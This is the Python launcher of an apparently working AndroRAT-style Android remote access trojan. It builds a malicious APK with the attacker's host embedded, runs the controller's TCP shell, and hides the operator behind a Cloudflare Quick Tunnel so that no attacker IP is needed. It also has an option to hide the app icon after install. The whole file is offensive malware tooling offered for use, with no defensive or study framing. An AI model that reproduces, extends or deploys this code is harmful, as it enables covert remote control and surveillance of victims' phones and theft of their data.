#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ilhancute.py

Improved AndroRAT-style tool with Cloudflare Quick Tunnel support.

Modes:
  --shell           Start the Python TCP server (local interpreter).
  --shell --tunnel Start the Python TCP server AND expose it through a
                    Cloudflare Quick Tunnel (trycloudflare.com URL).
  --build          Build the Android APK (needs -i/-p, or --tunnel).
  --build --tunnel Start the local TCP server, create a Cloudflare
                    Quick Tunnel, patch the APK config with the tunnel
                    hostname (no IP needed) and build the APK.

With --tunnel, no attacker IP is required: the tool starts a local TCP
server on 127.0.0.1:<port> (default 8000), creates a Cloudflare Quick
Tunnel in front of it, prints the public URL and (for --build) bakes
that hostname into the APK config.

Requires: python3, java (for --build), cloudflared (for --tunnel).
"""

import argparse
import os
import sys
import threading

# Repo root = parent of the ilhancute/ folder. utils.py and the smali
# paths used by build() are relative to the repo root.
BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, BASE_DIR)
os.chdir(BASE_DIR)

from utils import get_shell, build, stdOutput  # noqa: E402
from cloudflared_tunnel import QuickTunnel  # noqa: E402

DEFAULT_PORT = 8000


def err(msg):
    print(stdOutput("error") + msg)


def main():
    parser = argparse.ArgumentParser(prog="ilhancute")
    parser.add_argument("--build", help="For building the apk", action="store_true")
    parser.add_argument("--shell", help="For getting the Interpreter", action="store_true")
    parser.add_argument("--tunnel", help="Expose the local TCP server via a Cloudflare Quick Tunnel", action="store_true")
    parser.add_argument("-i", "--ip", metavar="<IP>", type=str, help="Attacker IP (required for --build without --tunnel)")
    parser.add_argument("-p", "--port", metavar="<Port>", type=str, default=None, help="Port (default 8000)")
    parser.add_argument("-o", "--output", metavar="<Apk Name>", type=str, default=None, help="Apk name (default karma.apk)")
    parser.add_argument("-icon", help="Visible icon after installing apk", action="store_true")
    parser.add_argument("--cloudflared", metavar="<path>", type=str, default=None, help="Path to cloudflared binary")
    args = parser.parse_args()

    port = int(args.port) if args.port else DEFAULT_PORT

    if args.build and not args.tunnel and not (args.ip and args.port):
        err("Arguments Missing")
        sys.exit(1)

    if args.shell:
        if args.tunnel:
            # Start the local TCP server in the background, then open a
            # Cloudflare Quick Tunnel in front of it and print the URL.
            t = threading.Thread(target=get_shell, args=("127.0.0.1", port), daemon=True)
            t.start()
            try:
                tunnel = QuickTunnel(port=port, protocol="tcp", binary=args.cloudflared)
                tunnel.start()
                host = tunnel.wait(timeout=30)
            except Exception as e:
                err(str(e))
                sys.exit(1)
            print(stdOutput("info") + "Share this URL with the controller:")
            print("  https://" + host)
            print(stdOutput("info") + "The tunnel stays alive as long as this tool runs (Ctrl+C to stop).")
            t.join()
        else:
            get_shell("127.0.0.1", port)

    if args.build:
        icon = True if args.icon else None
        if args.tunnel:
            # Start the local TCP server in the background, create the
            # Cloudflare Quick Tunnel, take its hostname and bake it into
            # the APK config (no IP needed).
            t = threading.Thread(target=get_shell, args=("127.0.0.1", port), daemon=True)
            t.start()
            try:
                tunnel = QuickTunnel(port=port, protocol="tcp", binary=args.cloudflared)
                tunnel.start()
                host = tunnel.wait(timeout=30)
            except Exception as e:
                err(str(e))
                sys.exit(1)
            # Patch the smali config with the tunnel hostname and port 443
            # (the public endpoint of a tcp:// quick tunnel).
            build(host, "443", args.output, False, None, icon)
            print(stdOutput("success") + "APK built.")
            print(stdOutput("info") + "Share this URL with the controller:")
            print("  https://" + host)
            print(stdOutput("info") + "The tunnel stays alive as long as this tool runs (Ctrl+C to stop).")
            # Keep the tunnel alive until interrupted.
            try:
                import signal
                signal.pause()
            except Exception:
                threading.Event().wait()
        else:
            build(args.ip, port, args.output, False, None, icon)


if __name__ == "__main__":
    main()
